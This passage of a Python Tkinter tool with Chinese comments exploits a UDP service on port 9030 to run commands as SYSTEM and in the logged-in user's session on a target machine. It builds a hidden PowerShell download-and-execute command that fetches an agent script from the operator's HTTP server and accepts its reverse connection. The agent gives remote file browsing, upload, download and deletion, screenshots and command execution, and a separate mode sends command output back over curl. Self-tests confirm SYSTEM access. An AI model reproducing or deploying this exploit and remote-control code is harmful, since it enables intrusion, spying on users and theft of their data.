        self.single_batch = tk.Text(body, height=4, wrap="none")
        bsb = ttk.Scrollbar(body, orient="vertical", command=self.single_batch.yview)
        self.single_batch.configure(yscrollcommand=bsb.set)
        self.single_batch.pack(side=tk.TOP, fill=tk.X)
        bsb.pack_forget()

        ttk.Label(single, text="每条命令 = 一次 killallproc（cmd3 写入 kill3.bat 后立即执行）；"
                               "http 回传需本机接收端可达，目标机需有 curl.exe。",
                  foreground="#555", justify=tk.LEFT).pack(fill=tk.X, padx=8)

        outbox = ttk.Frame(single)
        outbox.pack(fill=tk.BOTH, expand=True, padx=6, pady=6)
        self.single_out = tk.Text(outbox, height=10, wrap="word")
        osb = ttk.Scrollbar(outbox, orient="vertical", command=self.single_out.yview)
        self.single_out.configure(yscrollcommand=osb.set)
        self.single_out.pack(side=tk.LEFT, fill=tk.BOTH, expand=True)
        osb.pack(side=tk.LEFT, fill=tk.Y)

        # --- 日志 ---
        lg = ttk.Frame(nb)
        nb.add(lg, text="会话日志")
        self.logbox = tk.Text(lg, height=10, state=tk.DISABLED, wrap="word")
        lv = ttk.Scrollbar(lg, orient="vertical", command=self.logbox.yview)
        self.logbox.configure(yscrollcommand=lv.set)
        self.logbox.pack(side=tk.LEFT, fill=tk.BOTH, expand=True, padx=(4, 0), pady=4)
        lv.pack(side=tk.LEFT, fill=tk.Y, pady=4)

    # ---- 事件泵 ----------------------------------------------------------
    def _pump(self):
        while True:
            try:
                fn = self.ui_queue.get_nowait()
            except queue.Empty:
                break
            try:
                fn()
            except Exception as exc:  # noqa: BLE001
                self.log("UI 回调异常: %s" % exc, "err")
        self.root.after(120, self._pump)

    def post(self, fn):
        self.ui_queue.put(fn)

    def bg(self, fn):
        def runner():
            try:
                fn()
            except Exception as exc:  # noqa: BLE001
                self.post(lambda: self.log("操作失败: %s" % exc, "err"))
        threading.Thread(target=runner, daemon=True).start()

    # ---- 日志 ------------------------------------------------------------
    def log(self, msg, kind="info"):
        ts = time.strftime("%H:%M:%S")
        line = "[%s] %s\n" % (ts, msg)
        self.logbox.configure(state=tk.NORMAL)
        self.logbox.insert(tk.END, line)
        self.logbox.see(tk.END)
        self.logbox.configure(state=tk.DISABLED)
        try:
            self.transfer_log.insert(tk.END, line)
            self.transfer_log.see(tk.END)
        except Exception:  # noqa: BLE001
            pass

    def _clear_log(self):
        self.logbox.configure(state=tk.NORMAL)
        self.logbox.delete("1.0", tk.END)
        self.logbox.configure(state=tk.DISABLED)
        self.transfer_log.delete("1.0", tk.END)

    def _save_log(self):
        path = filedialog.asksaveasfilename(title="导出日志", defaultextension=".log",
                                            filetypes=[("日志", "*.log"), ("全部", "*.*")])
        if not path:
            return
        try:
            with open(path, "w", encoding="utf-8") as fh:
                fh.write(self.logbox.get("1.0", tk.END))
            self.log("日志已导出：%s" % path)
        except OSError as exc:
            messagebox.showerror("导出失败", str(exc))

    # ---- 工具 ------------------------------------------------------------
    def _guess_ip(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            ip = s.getsockname()[0]
            s.close()
            return ip
        except Exception:  # noqa: BLE001
            return "127.0.0.1"

    def _need_auth(self):
        if not self.auth.get():
            messagebox.showwarning("需要授权确认", "请先勾选「仅对已获授权的主机操作」。")
            return False
        return True

    def _need_agent(self):
        if not self.agent:
            messagebox.showwarning("未连接", "请先「投放 Agent 并监听」，等待 Agent 回连。")
            return False
        return True

    def _require_auth_or_confirm(self, risky, hint):
        if not self._need_auth():
            return False
        if risky and not messagebox.askyesno("二次确认", "即将执行：%s\n确定继续？" % hint):
            return False
        return True

    # ---- 9030 ------------------------------------------------------------
    def on_detect(self):
        def job():
            host = self.var_mmpc.get().strip()
            port = int(self.var_udp.get())
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(2.0)
            s.sendto(b'{"type":"desktop-type"}', (host, port))
            try:
                data, peer = s.recvfrom(256)
                self.post(lambda: self.log("9030 应答 %s: %s" % (peer, data.decode("utf-8", "replace"))))
                self.post(lambda: self.status.set("9030 可达"))
            except socket.timeout:
                self.post(lambda: self.log("9030 无应答（可能未启动/被防火墙拦截）", "err"))
            finally:
                s.close()
        self.bg(job)

    def on_quick(self, name, obj, hint, risky):
        if not self._require_auth_or_confirm(risky, hint):
            return

        def job():
            host = self.var_mmpc.get().strip()
            port = int(self.var_udp.get())
            raw = json.dumps(obj, separators=(",", ":")).encode("utf-8")
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(1.5)
            s.sendto(raw, (host, port))
            self.post(lambda: self.log("9030 → %s:%d %s" % (host, port, raw.decode())))
            try:
                data, peer = s.recvfrom(256)
                self.post(lambda: self.log("9030 ← %s: %s" % (peer, data.decode("utf-8", "replace"))))
            except socket.timeout:
                pass
            finally:
                s.close()
        self.bg(job)

    # ---- Agent 投放 / 回连 -----------------------------------------------
    def on_start_agent(self):
        if not self._need_auth():
            return
        if self.agent:
            messagebox.showinfo("已连接", "Agent 已在线，请先断开。")
            return
        if not messagebox.askyesno(
                "确认投放", "将向 %s:%s 发送 killallproc，目标会写入 kill3.bat 并以 SYSTEM 执行 PowerShell。\n继续？"
                % (self.var_mmpc.get().strip(), self.var_udp.get())):
            return
        srv = self.var_srv.get().strip()
        rport = int(self.var_port.get())
        hport = int(self.var_http.get())
        host = self.var_mmpc.get().strip()
        try:
            script = build_agent_script(srv, rport)
            self.httpd = ScriptServer("0.0.0.0", hport, script)
            self.httpd.start()
        except OSError as exc:
            messagebox.showerror("HTTP 启动失败", str(exc))
            return
        cmd3 = build_cmd3(srv, hport)
        payload = build_payload(cmd3)
        if len(payload) > MAX_PAYLOAD:
            messagebox.showerror("载荷过大", "JSON %d B > 1023 B" % len(payload))
            return
        self.log("HTTP 分发已启动：http://%s:%d/agent.ps1（%d B）" % (srv, hport, len(script)))
        self.log("9030 载荷：%s（%d B）" % (cmd3, len(payload)))
        self.listen_stop = False
        self.listener = threading.Thread(target=self._listen_loop, args=(rport, "system"), daemon=True)
        self.listener.start()
        self.status.set("等待 Agent 回连 %s:%d …" % (srv, rport))

        def send():
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.sendto(payload, (host, int(self.var_udp.get())))
            s.close()
            self.post(lambda: self.log("已发送 killallproc → %s:%d" % (host, int(self.var_udp.get()))))
        threading.Thread(target=send, daemon=True).start()

    def on_start_user_agent(self):
        """用 9030 multi-config 在登录用户会话（winsta0\\default）投放截图 Agent。

        REA: FUN_0043afa0 最终调用
        CreateProcessAsUserW(explorerToken, NULL, param_1, ...) —— param_1 是完整的
        LPWSTR 命令行，因此 exePath 可以带参数，交给 powershell 下载并执行同一份 Agent。
        """
        if not self._need_auth():
            return
        if self.user_agent:
            messagebox.showinfo("已连接", "用户会话 Agent 已在线。")
            return
        if not messagebox.askyesno(
                "确认投放（用户会话）",
                "将向 %s:%s 发送 multi-config，以**登录用户**身份在 winsta0\\default 启动 PowerShell。\n继续？"
                % (self.var_mmpc.get().strip(), self.var_udp.get())):
            return
        srv = self.var_srv.get().strip()
        rport = int(self.var_port_user.get())
        hport = int(self.var_http.get())
        host = self.var_mmpc.get().strip()
        try:
            script = build_agent_script(srv, rport)
            if not self.httpd:
                self.httpd = ScriptServer("0.0.0.0", hport, script)
                self.httpd.start()
        except OSError as exc:
            messagebox.showerror("HTTP 启动失败", str(exc))
            return
        url = "http://%s:%d/agent.ps1" % (srv, hport)
        cmdline = ('powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass '
                   '-Command "IEX((New-Object Net.WebClient).DownloadString(\'%s\'))"' % url)
        obj = {"type": "multi-config", "exePath": cmdline}
        payload = json.dumps(obj, separators=(",", ":"), ensure_ascii=False).encode("utf-8")
        if len(payload) > MAX_PAYLOAD:
            messagebox.showerror("载荷过大", "JSON %d B > 1023 B" % len(payload))
            return
        self.log("9030 multi-config 载荷：%s（%d B）" % (cmdline, len(payload)))
        self.listen_stop = False
        t = threading.Thread(target=self._listen_loop, args=(rport, "user"), daemon=True)
        t.start()
        self.status.set("等待用户会话 Agent 回连 %s:%d …" % (srv, rport))

        def send():
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.sendto(payload, (host, int(self.var_udp.get())))
            s.close()
            self.post(lambda: self.log("已发送 multi-config → %s:%d" % (host, int(self.var_udp.get()))))
        threading.Thread(target=send, daemon=True).start()

    def _listen_loop(self, port, kind="system"):
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            srv.bind(("0.0.0.0", port))
            srv.listen(4)
            srv.settimeout(1.0)
        except OSError as exc:
            self.post(lambda: self.log("监听失败: %s" % exc, "err"))
            self.post(lambda: self.status.set("监听失败"))
            return
        self.post(lambda: self.log("TCP 监听 0.0.0.0:%d" % port))
        deadline = time.time() + 180
        while not self.listen_stop and time.time() < deadline:
            try:
                conn, peer = srv.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            try:
                agent = Agent(conn)
                hello = agent._line()
                if not hello.startswith("HELLO "):
                    conn.close()
                    continue
                agent.greeting = hello[6:]
                agent.kind = kind
                if kind == "user":
                    self.user_agent = agent
                else:
                    self.agent = agent
                self.post(lambda a=agent, p=peer, k=kind: self._on_agent_ready(a, p, k))
                break
            except Exception as exc:  # noqa: BLE001
                self.post(lambda e=exc: self.log("握手失败: %s" % e, "err"))
        srv.close()

    def _on_agent_ready(self, agent, peer, kind="system"):
        parts = agent.greeting.split("|")
        if kind == "user":
            self.agent_info.set("用户会话 Agent: %s  Session=%s" % (
                parts[0] if parts else "?", parts[1] if len(parts) > 1 else "?"))
            self.log("用户会话 Agent 已回连 %s:%s → %s" % (peer[0], peer[1], agent.greeting))
        else:
            self.agent_info.set("SYSTEM Agent: %s  Session=%s" % (
                parts[0] if parts else "?", parts[1] if len(parts) > 1 else "?"))
            self.log("SYSTEM Agent 已回连 %s:%s → %s" % (peer[0], peer[1], agent.greeting))
        self.status.set("Agent 在线（%s）：%s" % (kind, peer[0]))
        if kind == "user":
            self.post(self.on_shot)
            return
        def init():
            try:
                info = agent.info()
                self.post(lambda: self.log("INFO: " + " | ".join(info)))
                pwd = agent.pwd()
                self.remote_path = pwd
                self.post(lambda: self.path_var.set(pwd))
                self.post(self.on_refresh)
            except Exception as exc:  # noqa: BLE001
                self.post(lambda: self.log("初始化失败: %s" % exc, "err"))
        threading.Thread(target=init, daemon=True).start()

    def on_disconnect(self):
        self.listen_stop = True
        for attr in ("agent", "user_agent"):
            a = getattr(self, attr, None)
            if a:
                try:
                    a.bye()
                except Exception:  # noqa: BLE001
                    pass
                a.close()
                setattr(self, attr, None)
        if self.httpd:
            self.httpd.stop()
            self.httpd = None
        self.status.set("已断开")
        self.agent_info.set("Agent: -")
        self.log("已断开 Agent / 停止分发")

    # ---- 文件操作 --------------------------------------------------------
    def on_refresh(self):
        if not self._need_agent():
            return
        path = self.path_var.get().strip() or "\\"

        def job():
            entries = self.agent.ls(path)
            def apply():
                self.remote_path = path
                self.path_var.set(path)
                self.remote_entries = entries
                self.tree.delete(*self.tree.get_children())
                for e in entries:
                    self.tree.insert("", tk.END, values=(
                        ("[DIR] " if e["dir"] else "") + e["name"],
                        "" if e["dir"] else natural_size(e["size"]),
                        ticks_to_str(e["ticks"]),
                        "目录" if e["dir"] else "文件"))
            self.post(apply)
            self.post(lambda: self.log("列出 %s（%d 项）" % (path, len(entries))))
        self.bg(job)

    def _selected_name(self):
        sel = self.tree.selection()
        if not sel:
            return None
        text = self.tree.item(sel[0], "values")[0]
        return text[4:] if text.startswith("[DIR] ") else text

    def _selected_entry(self):
        name = self._selected_name()
        if name is None:
            return None
        for e in self.remote_entries:
            if e["name"] == name:
                return e
        return None

    def _join(self, base, name):
        if base.endswith("\\"):
            return base + name
        return base + "\\" + name

    def on_open_selected(self):
        if not self._need_agent():
            return
        e = self._selected_entry()
        if not e:
            return
        target = self._join(self.remote_path, e["name"])
        if e["dir"]:
            self.path_var.set(target)
            self.on_refresh()
        else:
            self.on_download()

    def on_up(self):
        parent, _ = split_path(self.remote_path)
        self.path_var.set(parent or "\\")
        self.on_refresh()

    def on_goto(self):
        self.on_refresh()

    def on_download(self):
        if not self._need_agent():
            return
        e = self._selected_entry()
        if not e:
            messagebox.showinfo("未选择", "请先选择一个文件。")
            return
        if e["dir"]:
            messagebox.showinfo("目录", "暂不支持整目录下载，请进入目录后选择文件。")
            return
        local = filedialog.asksaveasfilename(title="保存到本机", initialfile=e["name"])
        if not local:
            return
        remote = self._join(self.remote_path, e["name"])

        def job():
            def prog(done, total):
                self.post(lambda: self.status.set("下载 %s：%s / %s" % (
                    e["name"], natural_size(done), natural_size(total))))
            n = self.agent.download(remote, local, e["size"], prog)
            self.post(lambda: self.log("下载完成 %s → %s（%d B）" % (remote, local, n)))
            self.post(lambda: self.status.set("下载完成"))
        self.bg(job)

    def on_upload(self):
        if not self._need_agent():
            return
        local = filedialog.askopenfilename(title="选择要上传的文件")
        if not local:
            return
        remote = self._join(self.remote_path, os.path.basename(local))

        def job():
            def prog(done, total):
                self.post(lambda: self.status.set("上传 %s：%s / %s" % (
                    os.path.basename(local), natural_size(done), natural_size(total))))
            n = self.agent.put_file(local, remote, prog)
            self.post(lambda: self.log("上传完成 %s → %s（%d B）" % (local, remote, n)))
            self.post(lambda: self.status.set("上传完成"))
            self.post(self.on_refresh)
        self.bg(job)

    def on_mkdir(self):
        if not self._need_agent():
            return
        name = self._ask("新建文件夹", "文件夹名：")
        if not name:
            return
        path = self._join(self.remote_path, name)

        def job():
            r = self.agent.op("MKDIR", path)
            self.post(lambda: self.log("MKDIR %s → %s" % (path, r)))
            self.post(self.on_refresh)
        self.bg(job)

    def on_rename(self):
        if not self._need_agent():
            return
        e = self._selected_entry()
        if not e:
            return
        new = self._ask("重命名", "新名称：", e["name"])
        if not new or new == e["name"]:
            return

        def job():
            src = self._join(self.remote_path, e["name"])
            dst = self._join(self.remote_path, new)
            r = self.agent.op("REN", src, dst)
            self.post(lambda: self.log("REN %s → %s：%s" % (src, dst, r)))
            self.post(self.on_refresh)
        self.bg(job)

    def on_delete(self):
        if not self._need_agent():
            return
        e = self._selected_entry()
        if not e:
            return
        if not messagebox.askyesno("确认删除", "删除 %s（%s）？此操作不可恢复。"
                                   % (e["name"], "目录" if e["dir"] else "文件")):
            return

        def job():
            path = self._join(self.remote_path, e["name"])
            r = self.agent.op("RM", path)
            self.post(lambda: self.log("RM %s → %s" % (path, r)))
            self.post(self.on_refresh)
        self.bg(job)

    def on_copy(self):
        e = self._selected_entry()
        if not e:
            return
        self.clipboard = self._join(self.remote_path, e["name"])
        self.log("已复制（远程路径）：%s" % self.clipboard)

    def on_paste(self):
        if not self._need_agent() or not self.clipboard:
            return
        _, name = split_path(self.clipboard)
        dst = self._join(self.remote_path, name)

        def job():
            r = self.agent.op("CP", self.clipboard, dst)
            self.post(lambda: self.log("CP %s → %s：%s" % (self.clipboard, dst, r)))
            self.post(self.on_refresh)
        self.bg(job)

    def _ask(self, title, prompt, initial=""):
        from tkinter import simpledialog
        return simpledialog.askstring(title, prompt, initialvalue=initial, parent=self.root)

    # ---- 截图 ------------------------------------------------------------
    def on_shot(self):
        target = self.user_agent or self.agent
        if not target:
            messagebox.showwarning("未连接", "请先投放 Agent。")
            return
        if not self.user_agent:
            self.log("注意：当前只有 SYSTEM Agent（Session 0），截图可能是黑屏；"
                     "如需真实桌面，请「投放截图 Agent」。", "err")
        def job():
            self.post(lambda: self.status.set("截图中…"))
            data = target.shot()
            path = os.path.join(tempfile.gettempdir(), "oe_rce_shot_%d.png" % int(time.time()))
            with open(path, "wb") as fh:
                fh.write(data)
            self.last_shot = path
            self.post(lambda: self._show_shot(path, len(data)))
        self.bg(job)

    def _show_shot(self, path, size):
        try:
            self._shot_img = tk.PhotoImage(file=path)
        except Exception as exc:  # noqa: BLE001
            self.log("截图已保存但无法预览：%s" % exc, "err")
            self.shot_info.set("已保存 %s（%s）" % (path, natural_size(size)))
            return
        self.shot_info.set("%s  %s" % (os.path.basename(path), natural_size(size)))
        self.log("截图完成：%s（%s）" % (path, natural_size(size)))
        self.status.set("截图完成")
        self._redraw_shot()

    def _redraw_shot(self):
        if not self._shot_img:
            return
        cw = max(1, self.canvas.winfo_width())
        ch = max(1, self.canvas.winfo_height())
        iw, ih = self._shot_img.width(), self._shot_img.height()
        scale = min(cw / float(iw), ch / float(ih), 1.0)
        self.canvas.delete("all")
        if scale < 1.0:
            img = self._shot_img.subsample(int(1 / scale), int(1 / scale))
        else:
            img = self._shot_img
        self.canvas.create_image(cw // 2, ch // 2, image=img)
        self.canvas.image = img

    def on_save_shot(self):
        if not self.last_shot or not os.path.exists(self.last_shot):
            messagebox.showinfo("无截图", "请先截图。")
            return
        dst = filedialog.asksaveasfilename(title="保存截图", defaultextension=".png",
                                           filetypes=[("PNG", "*.png")])
        if not dst:
            return
        try:
            with open(self.last_shot, "rb") as src, open(dst, "wb") as out:
                out.write(src.read())
            self.log("截图已保存：%s" % dst)
        except OSError as exc:
            messagebox.showerror("保存失败", str(exc))

    # ---- 命令执行 --------------------------------------------------------
    def on_exec(self):
        if not self._need_agent():
            return
        cmd = self.var_exec.get().strip()
        if not cmd:
            return

        def job():
            out = self.agent.exec_cmd(cmd)
            self.post(lambda: self._append_exec(cmd, out))
        self.bg(job)

    def _append_exec(self, cmd, out):
        self.exec_out.insert(tk.END, "> %s\n%s\n" % (cmd, out))
        self.exec_out.see(tk.END)
        self.log("EXEC %s → %d 字符" % (cmd, len(out)))


    # ---- 单命令（每次 killallproc 一条） ---------------------------------
    def _ensure_exfil(self):
        if self.exfil is not None:
            return True
        try:
            port = int(self.var_exfil_port.get())
        except ValueError:
            messagebox.showwarning("端口无效", "请填写有效的接收端口。")
            return False
        try:
            self.exfil = ExfilServer("0.0.0.0", port, self._on_exfil_record)
            self.exfil.start()
        except OSError as exc:
            messagebox.showerror("无法监听", "端口 %d 监听失败：%s" % (port, exc))
            return False
        self.exfil_state.set("接收中 :%d" % port)
        try:
            self.btn_exfil.configure(text="停止接收")
        except Exception:  # noqa: BLE001
            pass
        self.log("单命令接收端已启动：0.0.0.0:%d" % port)
        return True

    def _on_exfil_record(self, path, peer, body):
        self.post(lambda: self._append_single(path, peer, body))

    def _append_single(self, path, peer, body):
        ts = time.strftime("%H:%M:%S")
        text = "[%s] %s <- %s:%s\n%s\n" % (ts, path, peer[0], peer[1], body)
        try:
            self.single_out.insert(tk.END, text)
            self.single_out.see(tk.END)
        except Exception:  # noqa: BLE001
            pass
        self.log("单命令回传 %s<-%s:%s %d B" % (path, peer[0], peer[1], len(body)))

    def on_exfil_toggle(self):
        if self.exfil is not None:
            self.exfil.stop()
            self.exfil = None
            self.exfil_state.set("接收未启动")
            try:
                self.btn_exfil.configure(text="启动接收")
            except Exception:  # noqa: BLE001
                pass
            self.log("单命令接收端已停止")
        else:
            self._ensure_exfil()

    def _single_send(self, cmd):
        self._single_tag += 1
        tag = self._single_tag
        payload, cmd3 = build_single_payload(
            cmd,
            self.var_srv.get().strip(),
            self.var_exfil_port.get().strip() or EXFIL_PORT,
            tag=tag,
            exfil=self.var_exfil_mode.get(),
        )
        host = self.var_mmpc.get().strip()
        port = int(self.var_udp.get())
        sk = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sk.settimeout(1.0)
        try:
            sk.sendto(payload, (host, port))
        finally:
            sk.close()
        self.post(lambda: self.log(
            "单命令 → %s:%d tag=%d (%d B) %s" % (host, port, tag, len(payload), cmd)))
        return len(payload)

    def on_single_send(self):
        if not self._need_auth():
            return
        cmd = self.var_single.get().strip()
        if not cmd:
            messagebox.showinfo("无命令", "请输入一条命令。")
            return
        if self.var_exfil_mode.get() == "http" and not self._ensure_exfil():
            return
        def job():
            try:
                self._single_send(cmd)
            except ValueError as exc:
                self.post(lambda: messagebox.showerror("载荷超限", str(exc)))
        self.bg(job)

    def on_single_batch(self):
        if not self._need_auth():
            return
        lines = [ln.strip() for ln in self.single_batch.get("1.0", tk.END).splitlines()]
        cmds = [ln for ln in lines if ln]
        if not cmds:
            messagebox.showinfo("无命令", "请在批量框里每行写一条命令。")
            return
        if self.var_exfil_mode.get() == "http" and not self._ensure_exfil():
            return

        def job():
            for cmd in cmds:
                try:
                    self._single_send(cmd)
                except ValueError as exc:
                    self.post(lambda e=exc: self.log("跳过超长命令：%s" % e, "err"))
                time.sleep(0.6)
        self.bg(job)

    # ---- 截图模式（CI/演示） --------------------------------------------
    def _apply_shot(self):
        state = (self.shot_state or "").lower()
        if not state:
            return
        try:
            if state in ("files", "file"):
                self.nb.select(0)
            elif state in ("log", "session"):
                self.nb.select(5)
            elif state in ("single", "cmd1"):
                self.nb.select(4)
            elif state in ("exec", "cmd"):
                self.nb.select(3)
            elif state in ("shot", "screenshot"):
                self.nb.select(1)
        except Exception:  # noqa: BLE001
            pass

    def _grab_shot(self):
        try:
            from PIL import ImageGrab
        except Exception:  # noqa: BLE001
            ImageGrab = None
        try:
            if ImageGrab is not None:
                ImageGrab.grab().save(self.shot)
            else:
                os.system("import -window root '%s'" % self.shot)
            self.log("已保存界面截图：%s" % self.shot)
        except Exception as exc:  # noqa: BLE001
            sys.stderr.write("screenshot failed: %s\n" % exc)
        try:
            self.root.destroy()
        except Exception:  # noqa: BLE001
            pass


def agent_test(out_dir, srv="127.0.0.1", rev_port=4545, http_port=8085, wait=90):
    """无界面自检：完整跑一遍 GUI 依赖的 Agent 协议（LS/GET/PUT/MKDIR/REN/CP/RM/SHOT/EXEC）。"""
    os.makedirs(out_dir, exist_ok=True)
    result = {"steps": [], "verdict": "FAIL"}

    def step(name, ok, detail=""):
        result["steps"].append({"name": name, "ok": bool(ok), "detail": str(detail)[:400]})
        print("  [%s] %s %s" % ("ok  " if ok else "FAIL", name, detail))
        return ok

    script = build_agent_script(srv, rev_port)
    httpd = ScriptServer("0.0.0.0", http_port, script)
    httpd.start()

    accepted = {}
    def listener():
        srv_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv_sock.bind(("0.0.0.0", rev_port))
        srv_sock.listen(2)
        srv_sock.settimeout(wait)
        try:
            conn, peer = srv_sock.accept()
            a = Agent(conn)
            hello = a._line()
            if hello.startswith("HELLO "):
                a.greeting = hello[6:]
            accepted["agent"] = a
            accepted["hello"] = hello
            accepted["peer"] = peer
        except Exception as exc:  # noqa: BLE001
            accepted["error"] = str(exc)
        finally:
            srv_sock.close()

    t = threading.Thread(target=listener, daemon=True)
    t.start()
    time.sleep(0.5)

    cmd3 = build_cmd3(srv, http_port)
    payload = build_payload(cmd3)
    step("payload<=1023", len(payload) <= MAX_PAYLOAD, "%d B" % len(payload))

    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.sendto(payload, ("127.0.0.1", UDP_PORT))
    s.close()
    t.join(wait)

    if "agent" not in accepted:
        step("agent_connect", False, accepted.get("error", "no connection"))
        with open(os.path.join(out_dir, "results.json"), "w", encoding="utf-8") as fh:
            json.dump(result, fh, ensure_ascii=False, indent=2)
        print("RESULT: FAIL")
        return 1

    a = accepted["agent"]
    peer = accepted.get("peer")
    step("agent_connect", True, "hello=%r peer=%s" % (accepted.get("hello"), peer))
    step("hello_system", "nt authority\\system" in (accepted.get("hello") or "").lower(),
         accepted.get("hello"))

    workdir = "C:\\oe_gui_test"
    local_up = os.path.join(out_dir, "upload_src.bin")
    with open(local_up, "wb") as fh:
        fh.write(bytes(range(256)) * 64)      # 16 KiB
    local_down = os.path.join(out_dir, "download_dst.bin")
    try:
        info = a.info()
        step("INFO", len(info) >= 3, info)
        pwd = a.pwd()
        step("PWD", bool(pwd), pwd)
        entries = a.ls("C:\\")
        step("LS C:\\", len(entries) > 0, "%d entries" % len(entries))
        step("MKDIR", a.op("MKDIR", workdir).strip() == "OK")
        n = a.put_file(local_up, workdir + "\\src.bin")
        step("PUT 16KiB", n == os.path.getsize(local_up), "%d B" % n)
        listing = a.ls(workdir)
        step("LS workdir", any(e["name"] == "src.bin" for e in listing),
             [(e["name"], e["size"]) for e in listing])
        size = [e["size"] for e in listing if e["name"] == "src.bin"][0]
        got = a.download(workdir + "\\src.bin", local_down, size)
        same = open(local_down, "rb").read() == open(local_up, "rb").read()
        step("GET roundtrip", same and got == size, "%d B same=%s" % (got, same))
        step("REN", a.op("REN", workdir + "\\src.bin", workdir + "\\renamed.bin").strip() == "OK")
        step("CP", a.op("CP", workdir + "\\renamed.bin", workdir + "\\copy.bin").strip() == "OK")
        sess = a.greeting.split("|")[1] if "|" in (a.greeting or "") else "?"
        try:
            png = a.shot()
            shot_path = os.path.join(out_dir, "remote_shot.png")
            with open(shot_path, "wb") as fh:
                fh.write(png)
            step("SHOT png", len(png) > 100 and png[:8] == b"\x89PNG\r\n\x1a\n", "%d B" % len(png))
        except Exception as exc:  # noqa: BLE001
            if sess == "0":
                step("SHOT session0", True,
                     "Session 0 无交互桌面（预期）；真实截图需用户会话 Agent：%s" % exc)
            else:
                step("SHOT png", False, repr(exc))
        out = a.exec_cmd("whoami")
        step("EXEC whoami", "system" in out.lower(), out.strip()[:120])
        step("RM tree", a.op("RM", workdir).strip() == "OK")
        a.bye()
        result["peer"] = peer
        result["verdict"] = "PASS" if all(x["ok"] for x in result["steps"]) else "FAIL"
    except Exception as exc:  # noqa: BLE001
        step("exception", False, exc)
    finally:
        try:
            a.close()
        except Exception:  # noqa: BLE001
            pass
        httpd.stop()

    with open(os.path.join(out_dir, "results.json"), "w", encoding="utf-8") as fh:
        json.dump(result, fh, ensure_ascii=False, indent=2)
    print("RESULT:", result["verdict"])
    return 0 if result["verdict"] == "PASS" else 1


def single_cmd_test(out_dir, cmd="echo OE-SINGLE-CMD-OK", host="127.0.0.1",
                    udp_port=UDP_PORT, http_port=EXFIL_PORT, wait=60, oe_dir="",
                    require_system=False):
    """无界面自检：9030 单命令 → killallproc(cmd3=一条命令) → SYSTEM 执行 → curl 回传输出。"""
    os.makedirs(out_dir, exist_ok=True)
    result = {"steps": [], "verdict": "FAIL", "cmd": cmd, "cmd3": "",
              "payload_bytes": 0, "records": [], "kill3": {}}

    def step(name, ok, detail=""):
        result["steps"].append({"name": name, "ok": bool(ok), "detail": str(detail)[:600]})
        print("  [%s] %s %s" % ("ok  " if ok else "FAIL", name, detail))
        return ok

    records = []

    def on_record(path, peer, body):
        records.append({"path": path, "peer": "%s:%d" % peer,
                        "len": len(body), "body": body})

    srv = ExfilServer("0.0.0.0", http_port, on_record)
    srv.start()
    try:
        tag = int(time.time()) % 100000
        payload, cmd3 = build_single_payload(cmd, "127.0.0.1", http_port, tag=tag)
        result["cmd3"] = cmd3
        result["payload_bytes"] = len(payload)
        step("payload<=1023", len(payload) <= MAX_PAYLOAD, "%d B" % len(payload))
        step("cmd3_single_line", "\n" not in cmd3 and "\r" not in cmd3, cmd3)
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.sendto(payload, (host, int(udp_port)))
        sock.close()
        deadline = time.time() + wait
        while time.time() < deadline and not records:
            time.sleep(0.3)
        step("exfil_record", bool(records),
             "records=%d" % len(records) if records else "no HTTP POST within %ss" % wait)
        if records:
            body = records[0]["body"] or ""
            step("exfil_output_matches", "OE-SINGLE-CMD-OK" in body, body.strip()[:300])
            if require_system:
                step("exfil_system", "nt authority\\system" in body.lower(),
                     body.strip()[:300])
        if oe_dir:
            bat = os.path.join(oe_dir, "kill3.bat")
            exists = os.path.exists(bat)
            content = ""
            if exists:
                try:
                    content = io.open(bat, "r", encoding="utf-8", errors="replace").read()
                except Exception as exc:  # noqa: BLE001
                    content = "READ-ERROR: %r" % (exc,)
            result["kill3"] = {"path": bat, "exists": exists, "content": content[:2048]}
            step("kill3_written", exists and content.strip() == cmd3.strip(),
                 content.strip()[:300] if exists else "missing")
    except Exception as exc:  # noqa: BLE001
        step("exception", False, exc)
    finally:
        srv.stop()
        result["records"] = records
    result["verdict"] = "PASS" if result["steps"] and all(
        x["ok"] for x in result["steps"]) else "FAIL"
    with io.open(os.path.join(out_dir, "results.json"), "w", encoding="utf-8") as fh:
        json.dump(result, fh, ensure_ascii=False, indent=2)
    print("RESULT:", result["verdict"])
    return 0 if result["verdict"] == "PASS" else 1



def parse_argv(argv):
    opts = {"selftest": False, "shot": "", "agent_test": False, "out": "agent_test_out",
            "shot_state": "", "single_cmd_test": False, "cmd": "echo OE-SINGLE-CMD-OK",
            "exfil_port": EXFIL_PORT, "udp_port": UDP_PORT, "wait": 60, "oe_dir": "",
            "require_system": False}
    i = 0
    while i < len(argv):
        a = argv[i]
        if a == "--selftest":
            opts["selftest"] = True
        elif a == "--agent-test":
            opts["agent_test"] = True
        elif a == "--single-cmd-test":
            opts["single_cmd_test"] = True
        elif a == "--require-system":
            opts["require_system"] = True
        elif a == "--cmd" and i + 1 < len(argv):
            opts["cmd"] = argv[i + 1]
            i += 1
        elif a == "--exfil-port" and i + 1 < len(argv):
            opts["exfil_port"] = int(argv[i + 1])
            i += 1
        elif a == "--udp-port" and i + 1 < len(argv):
            opts["udp_port"] = int(argv[i + 1])
            i += 1
        elif a == "--wait" and i + 1 < len(argv):
            opts["wait"] = int(argv[i + 1])
            i += 1
        elif a == "--oe-dir" and i + 1 < len(argv):
            opts["oe_dir"] = argv[i + 1]
            i += 1
        elif a == "--out" and i + 1 < len(argv):
            opts["out"] = argv[i + 1]
            i += 1
        elif a == "--shot" and i + 1 < len(argv):
            opts["shot"] = argv[i + 1]
            i += 1
        elif a.startswith("--shot="):
            opts["shot"] = a.split("=", 1)[1]
